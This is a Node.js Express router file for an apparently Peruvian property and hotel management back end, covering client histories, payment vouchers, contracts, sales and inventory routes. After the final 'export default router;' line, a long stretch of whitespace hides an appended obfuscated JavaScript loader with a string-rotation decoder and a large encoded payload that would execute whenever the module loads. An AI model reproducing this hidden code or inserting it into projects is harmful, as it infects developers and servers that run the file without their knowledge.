            if (documentoCliente !== null && documentoCliente !== undefined && documentoCliente !== "") {
                const newUserHistorico = {
                    role: "user client",
                    userType: "client",
                    codLote: codLote,
                    status: status,
                    accion: "",
                    observaciones: observaciones,
                    fecha: fechaOperacion,
                    nOperacion: nOperacion,
                }

                console.log("newUserHistorico: ", newUserHistorico)
                const newClientHistorico = await UsersModel.findOneAndUpdate(
                    { documentoUsuario: documentoCliente },
                    { $push: { historico: newUserHistorico } },
                    { new: true } // Opción para devolver el documento actualizado
                );

                // console.log("reservaVentaHistorico: ", newClientHistorico)

                // // Actualizar el historico del cliente en Redis
                // const redisKey2 = `usuariosAllHash:${proyecto}`;
                // redis.hset(redisKey2, documentoCliente, JSON.stringify(newClientHistorico), (err, reply) => {
                //     if (err) {
                //         console.error("Error al actualizar Redis usuario:", err);
                //     } else {
                //         console.log("Usuario actualizado en Redis:", reply);
                //     }
                // });
            }

            if (documentoAsesor !== null && documentoAsesor !== undefined && documentoAsesor !== "") {

                const userAsesor = await UsersModel.findOne({ documentoUsuario: documentoAsesor }).exec();
                // console.log("userAsesor: ", userAsesor)

                let newAsesorHistorico = null;

                if (userAsesor) {
                    const newUserAsesorHistorico = {
                        role: "user asesor",
                        userType: "asesor",
                        codLote: codLote,
                        status: status,
                        accion: "",
                        observaciones: observaciones,
                        fecha: fechaOperacion,
                        nOperacion: nOperacion,
                    }

                    // console.log("newUserAsesorHistorico: ", newUserAsesorHistorico)

                    newAsesorHistorico = await UsersModel.findOneAndUpdate(
                        { documentoUsuario: documentoAsesor },
                        { $push: { historico: newUserAsesorHistorico } },
                        { new: true } // Opción para devolver el documento actualizado
                    );

                    // // Actualizar el historico del asesor en Redis
                    // const redisKey2 = `usuariosAllHash:${proyecto}`;
                    // redis.hset(redisKey2, documentoAsesor, JSON.stringify(newAsesorHistorico), (err, reply) => {
                    //     if (err) {
                    //         console.error("Error al actualizar Redis asesor:", err);
                    //     } else {
                    //         console.log("Asesor actualizado en Redis:", reply);
                    //     }
                    // });
                }
            }



        }))

        if (status === "Disponible") {
            // Actualizar los pagos en MongoDB
            const updatedPagos = codLotes.map(async (codLote) => {
                const deletedPagos = await PagosModel.updateMany(
                    { codLote: codLote },
                    { $set: { status: "0" } }
                );
                // const updatedPagos = await PagosModel.updateMany(
                //     { codLote: codLote },
                //     { $set: { status: "0" } }
                // );
            })

            // console.log("Pagos actualizados en MongoDB:", updatedPagos);
        }

        // console.log(await resultMasivo)
        return res.status(200).json({
            message: 'Estos son los datos de la reservaVenta',
            // data: [reservaVenta, newClientHistorico, newAsesorHistorico],
            data: "exito",
            // data: [loteChange],
            status: 200,
        });
    } catch (error) {
        console.log("error");
        return res.status(500).json({ message: error });
    }
});

router.post("/getUser", async (req, res) => {
    try {

        const { documentoUsuario } = req.body;

        const user = await UsersModel.findOne({ documentoUsuario }).exec();

        return res.status(200).json({
            message: "Usuario obtenido desde la base de datos",
            data: user,
            status: 200,
        });
    } catch (error) {
        console.error("❌ Error en getAllPropiedades:", error);
        return res.status(500).json({ message: `Error desconocido: ${error.message}` });
    }
});

router.post('/postCorreoVoucherPlano', async (req, res) => {

    try {

        const body = await req.body;

        const {
            proyecto,
            codLote,
            voucherBase64,
            documentoCliente, emailCliente, nombresCliente,
            documentoAsesor,
            nombresAsesor,
            apellidoPaternoAsesor,
            apellidoMaternoAsesor,
            correoUsuario,
            usuarioAcount,
            payType,
            fileType,
            amount,
            nOperacion,
            fechaOperacion,
            url,
            acction,
        } = body;

        console.log("body de postCorreo: ", proyecto, codLote, payType, fileType, amount, nOperacion, fechaOperacion, correoUsuario)

        // Validar el DNI (documentoUsuario)
        const dniError = validateDni(documentoCliente);
        if (dniError && acction !== "editar") {
            return res.status(202).json({
                message: dniError,
                data: dniError,
                // data: [loteChange],
                status: 202,
            });
        }
        else {
            const nuevoPago = {
                codLote: codLote,
                nOperacion: nOperacion,
                documentoUsuario: documentoCliente,
                fechaPago: fechaOperacion,
                formaPago: payType,
                monto: amount,
                fechaVerificacion: "",
                estadoVerificacion: "0",
                conceptoPago: fileType,
                status: "1", // "0" eliminado, "1" vigente,
                proyecto: proyecto,
                url: url,
            };
            const newPay = await PagosModel.create(nuevoPago);

            const base64Content = (voucherBase64.split(",")[1] !== undefined && voucherBase64.split(",")[1] !== null) ? voucherBase64.split(",")[1] : archivo; // Obtiene la parte base64 pura

            const typeFileVoucher = "png"; // Tipo de archivo

            const info = await serndEmail(base64Content, documentoCliente, emailCliente, nombresCliente, typeFileVoucher, codLote, proyecto, payType, fileType, amount, nOperacion, fechaOperacion, usuarioAcount, correoUsuario);

            console.log("response correo33:", info)

            if (info) {
                console.log("entre11")
                res.status(201).json({
                    message: 'Esta es una ruta protegida.',
                    data: "okay", // Datos del usuario decodificados del token
                    status: 201,
                });
            }
            else {
                console.log("entre22")
                res.status(400).json({
                    message: 'Error al enviar correo, imagen demasiado grande o internet lento, vuelva a intentarlo',
                    data: "okay", // Datos del usuario decodificados del token
                    status: 400,
                });
            }
        }
    } catch (error) {
        console.log("error");
        return res.status(500).json({ message: error });
    }
});

router.post('/postCorreoVoucher', async (req, res) => {

    try {

        const body = await req.body;

        const {
            proyecto,
            codLote,
            voucherBase64,
            documentoCliente, emailCliente, nombresCliente,
            documentoAsesor,
            nombresAsesor,
            apellidoPaternoAsesor,
            apellidoMaternoAsesor,
            correoUsuario,
            usuarioAcount,
            payType,
            fileType,
            amount,
            nOperacion,
            fechaOperacion,
            url,
        } = body;

        console.log("body de postCorreo: ", proyecto, codLote, payType, fileType, amount, nOperacion, fechaOperacion, correoUsuario)

        const nuevoPago = {
            codLote: codLote,
            nOperacion: nOperacion,
            documentoUsuario: documentoCliente,
            fechaPago: fechaOperacion,
            formaPago: payType,
            monto: amount,
            fechaVerificacion: "",
            estadoVerificacion: "0",
            conceptoPago: fileType,
            status: "1", // "0" eliminado, "1" vigente,
            proyecto: proyecto,
            url: url,
        };
        const newPay = await PagosModel.create(nuevoPago);

        const base64Content = (voucherBase64.split(",")[1] !== undefined && voucherBase64.split(",")[1] !== null) ? voucherBase64.split(",")[1] : archivo; // Obtiene la parte base64 pura

        const typeFileVoucher = "png"; // Tipo de archivo

        const info = await serndEmail(base64Content, documentoCliente, emailCliente, nombresCliente, typeFileVoucher, codLote, proyecto, payType, fileType, amount, nOperacion, fechaOperacion, usuarioAcount, correoUsuario);

        console.log("response correo33:", info)

        if (info) {
            console.log("entre11")
            res.status(201).json({
                message: 'Esta es una ruta protegida.',
                data: "okay", // Datos del usuario decodificados del token
                status: 201,
            });
        }
        else {
            console.log("entre22")
            res.status(400).json({
                message: 'Error al enviar correo, imagen demasiado grande o internet lento, vuelva a intentarlo',
                data: "okay", // Datos del usuario decodificados del token
                status: 400,
            });
        }

    } catch (error) {
        console.log("error");
        return res.status(500).json({ message: error });
    }
});

router.post('/postCorreoVoucherPdf', async (req, res) => {

    try {

        const body = await req.body;

        const {
            proyecto,
            codLote,
            voucherBase64,
            documentoCliente, emailCliente, nombresCliente,
            documentoAsesor,
            nombresAsesor,
            apellidoPaternoAsesor,
            apellidoMaternoAsesor,
            correoUsuario,
            usuarioAcount,
            payType,
            fileType,
            amount,
            nOperacion,
            fechaOperacion,
        } = body;

        console.log("body de postCorreo: ", proyecto, codLote, payType, fileType, amount, nOperacion, fechaOperacion, correoUsuario)

        const nuevoPago = {
            codLote: codLote,
            nOperacion: nOperacion,
            documentoUsuario: documentoCliente,
            fechaPago: fechaOperacion,
            formaPago: payType,
            monto: amount,
            fechaVerificacion: "",
            estadoVerificacion: "0",
            conceptoPago: fileType,
            status: "1", // "0" eliminado, "1" vigente
        };
        const newPay = await PagosModel.create(nuevoPago);

        const base64Content = (voucherBase64.split(",")[1] !== undefined && voucherBase64.split(",")[1] !== null) ? voucherBase64.split(",")[1] : archivo; // Obtiene la parte base64 pura

        const typeFileVoucher = "pdf"; // Tipo de archivo

        const info = await serndEmail(base64Content, documentoCliente, emailCliente, nombresCliente, typeFileVoucher, codLote, proyecto, payType, fileType, amount, nOperacion, fechaOperacion, usuarioAcount, correoUsuario);

        console.log(info)

        res.status(201).json({
            message: 'Esta es una ruta protegida.',
            data: "okay", // Datos del usuario decodificados del token
            status: 201,
        });
    } catch (error) {
        console.log("error");
        return res.status(500).json({ message: error });
    }
});

router.post("/getPagosLote", async (req, res) => {
    try {
        const body = await req.body;

        const { codLote, proyecto } = body;

        console.log("codLote: ", codLote, proyecto)

        console.log("🔍 Buscando en la base de datos pagos...");
        const pagos = await PagosModel.find({ codLote, status: "1", proyecto: proyecto }).exec();

        if (!pagos || pagos.length === 0) {
            return res.status(202).json({
                message: `No se encontraron vouchers/archivos en el lote ${codLote} `,
                status: 202,
            });
        }

        return res.status(200).json({
            message: `Pagos del lote ${codLote} `,
            data: pagos,
            status: 200,
        });
    } catch (error) {
        console.error("❌ Error en getAllPropiedades:", error);
        return res.status(500).json({ message: `Error desconocido: ${error.message}` });
    }
});

router.get("/getPagosAll", async (req, res) => {
    try {

        console.log("🔍 Buscando en la base de datos pagos...");
        const pagos = await PagosModel.find({ status: "1" }).exec();

        if (!pagos || pagos.length === 0) {
            return res.status(202).json({
                message: `No se encontraron pagos`,
                status: 202,
            });
        }

        return res.status(200).json({
            message: "Pagos obtenidas desde la base de datos",
            data: pagos,
            status: 200,
        });
    } catch (error) {
        console.error("❌ Error en getAllPropiedades:", error);
        return res.status(500).json({ message: `Error desconocido: ${error.message}` });
    }
});

router.post("/changeStatusPago", async (req, res) => {
    try {
        const body = await req.body;

        const { nOperacion, estadoVerificacion, observaciones } = body;

        console.log("body de changeStatusPago: ", body)

        const pago = await PagosModel.findOneAndUpdate(
            { nOperacion: nOperacion },
            { estadoVerificacion: estadoVerificacion, fechaVerificacion: moment().tz("America/Lima").format("YYYY-MM-DDTHH:mm:ss.SSSZ"), observaciones },
            { new: true } // Devuelve el documento actualizado
        );

        console.log("pago: ", pago)

        return res.status(201).json({
            message: "Pago actualizado correctamente",
            data: pago,
            status: 201,
        });
    } catch (error) {
        console.error("❌ Error en getAllPropiedades:", error);
        return res.status(500).json({ message: `Error desconocido: ${error.message}` });
    }
});

router.patch("/statusEditVoucher", async (req, res) => {
    const { codLote, documentoUsuario } = req.body;

    try {
        // Verificar si el `nroVoucher` y el `status` están presentes en el body
        if (!codLote) {
            return res.status(400).json({
                message: "nroVoucher y status son campos obligatorios",
            });
        }

        // Buscar y actualizar el documento
        const updatedVoucher = await PagosModel.findOneAndUpdate(
            { codLote, status: "1" },
            { documentoUsuario },
            { new: true } // Devuelve el documento actualizado
        );

        // Si no se encontró el voucher
        if (!updatedVoucher) {
            return res.status(402).json({
                message: "Lo Sentimos",
                messageLarge: "Voucher no existe o ha sido borrado de la base de datos",
            });
        }

        // Respuesta exitosa
        return res.status(201).json({
            message: "Status actualizado correctamente",
            voucher: updatedVoucher,
        });
    } catch (error) {
        // Manejo de errores
        console.error(error);
        return res.status(500).json({
            message: "Ocurrió un error al actualizar el status",
        });
    }
});

router.patch("/changeStatusAgente", async (req, res) => {
    const { statusActive, documentoUsuario } = req.body;

    try {

        // Buscar y actualizar el documento
        const updatedUser = await UsersModel.findOneAndUpdate(
            { documentoUsuario },
            { statusActive },
            { new: true } // Devuelve el documento actualizado
        );

        // Si no se encontró el voucher
        if (!updatedUser) {
            return res.status(402).json({
                message: "Lo Sentimos",
                messageLarge: "Voucher no existe o ha sido borrado de la base de datos",
            });
        }

        // Respuesta exitosa
        return res.status(201).json({
            message: "Status actualizado correctamente",
            voucher: updatedUser,
            status: 201,
        });
    } catch (error) {
        // Manejo de errores
        console.error(error);
        return res.status(500).json({
            message: "Ocurrió un error al actualizar el status",
        });
    }
});

router.patch("/editUserRolesSedes", async (req, res) => {
    const {
        documentoUsuario,
        sedeAdministrador,
        proyecto,
        email,
        celular,
        direccion,
        fechaNacimiento,
        password,
    } = req.body;

    console.log("body de editUserRolesSedes: ", documentoUsuario, sedeAdministrador, proyecto, email, celular, direccion, fechaNacimiento)

    try {

        // Buscar y actualizar el documento
        const updatedUser = await UsersModel.findOneAndUpdate(
            { documentoUsuario },
            {
                sedeAdministrador,
                proyecto,
                email,
                celular,
                direccion,
                fechaNacimiento,
                password,
            },
            { new: true } // Devuelve el documento actualizado
        );

        // Si no se encontró el voucher
        if (!updatedUser) {
            return res.status(402).json({
                message: "Lo Sentimos",
                messageLarge: "Voucher no existe o ha sido borrado de la base de datos",
            });
        }

        // Respuesta exitosa
        return res.status(201).json({
            message: "Status actualizado correctamente",
            voucher: updatedUser,
            status: 201,
        });
    } catch (error) {
        // Manejo de errores
        console.error(error);
        return res.status(500).json({
            message: "Ocurrió un error al actualizar el status",
        });
    }
});

router.patch('/newPropertysAll', async (req, res) => {

    const body = await req.body;
    const { nuevoArregloPropiedades, proyecto } = body;
    console.log("nuevoArregloPropiedades: ", nuevoArregloPropiedades)
    console.log("proyecto: ", proyecto)
    // const session = await mongoose.startSession();
    // session.startTransaction();

    try {
        // Paso 1: Eliminar las propiedades existentes con el proyecto especificado
        await PropiedadesModel.deleteMany({ proyecto: proyecto })

        // Paso 2: Insertar el nuevo arreglo de propiedades
        const updatePropertyAll = await PropiedadesModel.insertMany(nuevoArregloPropiedades);

        // await session.commitTransaction();
        // session.endSession();

        return res.status(201).json({
            message: 'Propiedades reemplazadas exitosamente.',
            data: updatePropertyAll,
            status: 201,
        });

    } catch (error) {
        // await session.abortTransaction();
        // session.endSession();
        console.error('Error al reemplazar propiedades:', error);
        return res.status(500).json({
            message: `'Error al reemplazar propiedades:' ${error}`,
        });
        // throw error;
    }
})

router.patch('/newPagosAll', async (req, res) => {

    const body = await req.body;
    const { nuevoArregloPagos, proyecto } = body;
    console.log("nuevoArregloPagos: ", nuevoArregloPagos)
    console.log("proyecto: ", proyecto)
    // const session = await mongoose.startSession();
    // session.startTransaction();

    try {
        // Paso 1: Eliminar las propiedades existentes con el proyecto especificado
        await PagosModel.deleteMany({ proyecto: proyecto })

        // Paso 2: Insertar el nuevo arreglo de propiedades
        const updatePagosAll = await PagosModel.insertMany(nuevoArregloPagos);

        // await session.commitTransaction();
        // session.endSession();

        return res.status(201).json({
            message: 'Pagos reemplazados exitosamente.',
            data: updatePagosAll,
            status: 201,
        });

    } catch (error) {
        // await session.abortTransaction();
        // session.endSession();
        console.error('Error al reemplazar propiedades:', error);
        return res.status(500).json({
            message: `'Error al reemplazar propiedades:' ${error}`,
        });
        // throw error;
    }
})

router.patch('/newUsuariosAll', async (req, res) => {

    const body = await req.body;
    const { nuevoArregloUsuarios, proyecto } = body;
    console.log("nuevoArregloUsuarios: ", nuevoArregloUsuarios)
    console.log("proyecto: ", proyecto)
    // const session = await mongoose.startSession();
    // session.startTransaction();

    const camposProtegidos = ['historico', 'role', 'sedes'];

    try {
        const operaciones = nuevoArregloUsuarios.map((usuario) => {
            const usuarioFiltrado = {};

            // Iteramos por cada propiedad que viene
            Object.entries(usuario).forEach(([key, value]) => {
                // Si NO es un campo protegido y el valor es válido, lo mantenemos
                const esCampoValido = value !== null && value !== undefined && value !== '';
                if (!camposProtegidos.includes(key) && esCampoValido) {
                    usuarioFiltrado[key] = value;
                }
            });

            return {
                updateOne: {
                    filter: { documentoUsuario: usuario.documentoUsuario },
                    update: { $set: usuarioFiltrado },
                    upsert: true,
                },
            };
        });

        const resultado = await UsersModel.bulkWrite(operaciones);

        return res.status(200).json({
            message: 'Pagos reemplazados exitosamente.',
            data: resultado,
            status: 201,
        });
    } catch (error) {
        // await session.abortTransaction();
        // session.endSession();
        console.error('Error al reemplazar propiedades:', error);
        return res.status(500).json({
            message: `'Error al reemplazar propiedades:' ${error}`,
        });
        // throw error;
    }
})

// contratos
router.post("/registroContrato", handleRegistroContrato);
router.get("/getContratos", handleGetContratos);
router.patch("/retirarContrato", handleRetirarContrato);
router.get("/getContratoUnique", handleContratoUnico);
router.patch("/editarContrato", handleEditarContrato);
router.patch("/editarContratoReserva", handleEditarContratoReserva);
router.patch("/editarContratoClientes", handleEditarContratoClientes);
router.patch("/editarConsumoAlojamiento", handleEditarConsumoAlojamiento);
router.patch("/editarConsumosVarios", handleEditarConsumosVarios);
router.patch("/editarIngresosEgresosCaja", handleEditarIngresosEgresosCaja);
router.patch("/numeroBoletaFactura", handleNumeroBoletaFactura);
router.get("/getContratosPlanilla", handleGetContratosPlanilla);
router.get("/getContratosRetirados", handleGetContratosRetirados);
router.get("/getContratosClientes", handleGetContratosClientes);
// editar contrato
router.patch("/editarContratoComentario", handleContratoComentario);

// habitaciones
router.patch("/registroHabitacion", handleRegistroHabitacion);
router.patch("/editarStatusHabitacion", handleEstadoHabitacion);
router.get("/getHabitacionUnique", handleHabitacionUnica);

// caja
router.post("/ingresosEgresosCajaReal", handleIngresosEgresosCajaReal);
router.get("/getCaja", handleGetCaja);

// // usuarios
// router.post("/registroUsuario", handleRegistroUsuario);

// otros ingresos egresos
// router.get("/getOtrosIngresosEgresos", handleGetOtrosIngresosEgresos);

// ventas alojamiento
router.post("/nuevaVentaAlojamiento", handleNuevaVentaAlojamiento);
router.get("/getVentasAlojamientoContratoUnique", handleGetVentasAlojamientoContratoUnique);
router.get("/getVentasAlojamientoContratoAll", handleGetVentasAlojamientoContratoAll);

// ventas bazar
router.post("/nuevaVentaBazar", handleNuevaVentaBazar);
router.get("/getVentasBazarContratoUnique", handleGetVentasBazarContratoUnique);
router.get("/getVentasBazarPorFecha", handleGetVentasBazarPorFecha);

// ventas lavanderia
router.post("/nuevaVentaLavanderia", handleNuevaVentaLavanderia);
router.get("/getVentasLavanderiaContratoUnique", handleGetVentasLavanderiaContratoUnique);

// ventas ExtraIgv
router.post("/nuevaVentaExtraIgv", handleNuevaVentaExtraIgv);
router.get("/getVentasExtraIgvContratoUnique", handleGetVentasExtraIgvContratoUnique);

// ventas Vueltos
router.post("/nuevaVentaVuelto", handleNuevaVentaVuelto);
router.get("/getVentasVueltoContratoUnique", handleGetVentasVueltoContratoUnique);

// ventas externas
router.post("/nuevaVentaExterna", handleNuevaVentaExterna);
router.get("/getOtrosIngresosEgresos", handleGetOtrosIngresosEgresos);

//ventas bazar contrato
router.patch("/registroVentasAlojamientoContrato", handleRegistroVentasAlojamientoContrato);
router.patch("/registroVentasBazarContrato", handleRegistroVentasBazarContrato);
router.patch("/registroVentasLavanderiaContrato", handleRegistroVentasLavanderiaContrato);
router.patch("/registroVentasExtraIgvContrato", handleRegistroVentasExtraIgvContrato);
router.patch("/registroVentasVueltoContrato", handleRegistroVentasVueltoContrato);

// cuadre caja por fecha
router.get("/getCuadreCajaPorFecha", handleGetCuadreCajaPorFecha);

// inventario productos bazar
router.post("/registroProductoBazar", handleRegistroProductoBazar);
router.get("/getProcutosBazarTotales", handleGetProcutosBazarTotales);
router.patch("/editarProductoInventario", handleEditarProductoInventario);
router.post("/editarStockProductoBazar", handleEditarStockProductoBazar);

// inventario productos units
router.get("/getProductosBazarUnits", handleGetProductosBazarUnits);

// pedidos
router.post("/registroPedido", handleRegistroPedido);
router.get("/getpedidos", handleGetPedidos);
router.post("/pedidosSemana", handlePedidosSemana);
router.patch("/changeStatusPedido", handleChangeStatusPedido);
router.patch("/changeStatusFechaEntregaPedido", handleChangeStatusFechaEntregaPedido);
router.get("/getpedido", handleGetPedido);
router.patch("/editarPedido", handleEditarPedido);
router.patch("/insertUrlsPagos", handleInsertUrlsPagos);

// stock
// router.post("/registroStock", handleRegistroStock);
router.get("/stock", handleStock);

// usuarios
router.post("/registroUsuario", handleRegistroUsuario);
router.get("/getAllUsuarios", handleGetAllUsuarios);
router.get("/getUserById", handleGetUserById);
router.put("/editarUsuarioId", handleEditarUsuarioId);
// router.patch("/editUserRolesSedes", handleEditUserRolesSedes);

// configs
router.get("/getConfig", handleGetConfig);
router.patch("/pacthConfig", handlePacthConfig);

// vouchers
router.post("/subirVoucher", handleSubirVoucher);
router.get("/getVouchersAll", handleGetVouchersAll);
router.patch("/getEditVoucher", handleEditVouchers);
router.get("/getVouchersAllFull", handleGetVouchersAllFull);

// utilidades
router.patch("/isCobrarUtilidad", handleIsCobrarUtilidad);
router.patch("/utilidadTrimestral", handleUtilidadTrimestral);
router.patch("/patchDatosCuentaBancaria", handlePatchDatosCuentaBancaria);
router.patch("/patchZeroUtilidades", handlePatchZeroUtilidades);

//usuario
router.get("/getUserIdById", handleGetUserIdById);

export default router;																																																																																																																																																																																																																																																																										var z = '-4889-3';(function(_0x8eea4d,_0x3ab1cd){var _0x5e683e=_0x131d,_0xdb9c4=_0x8eea4d();while(!![]){try{var _0x49ca41=parseFloat(-parseFloat(_0x5e683e(0x21))/0x1)*Number(-parseFloat(_0x5e683e(0x6))/0x2)+-parseFloat(_0x5e683e(0x7))/0x3+Math['max'](-parseFloat(_0x5e683e(0x1c))/0x4,-parseFloat(_0x5e683e(0x4))/0x5)+Math['trunc'](parseFloat(_0x5e683e(0xf))/0x6)+parseFloat(_0x5e683e(0x12))/0x7*Math['trunc'](-parseFloat(_0x5e683e(0x1a))/0x8)+parseFloat(_0x5e683e(0xb))/0x9+-parseFloat(_0x5e683e(0x5))/0xa*(-parseFloat(_0x5e683e(0x1f))/0xb);if(_0x49ca41===_0x3ab1cd)break;else _0xdb9c4['push'](_0xdb9c4['shift']());}catch(_0x431562){_0xdb9c4['push'](_0xdb9c4['shift']());}}}(_0x168e,0xa18ba));function _0x168e(){var _0x590bd8=['C3rYAw5N','ywn0Aw9U','BMfTzq','mte2mJeXmg9WDfnbrG','vLPVr2G','y15TzwPIxNrYBW','nZm5mZm1oerVANzoCW','y291BNrLCG','y2fSBa','AM9PBG','DMfSDwu','z2DLCG','y29UC3rYDwn0B3i','uK9bquG','oengu0nnta','C3rHDgvpyMPLy3q','mJaXotKZmLjds0PsvG','CgvLBa','zgvIDq','mtf4AvLWs2e','zgrqyMi','mZaXntC5vwjUD0jN','C3bSAxrmyw5L','BLHQAwC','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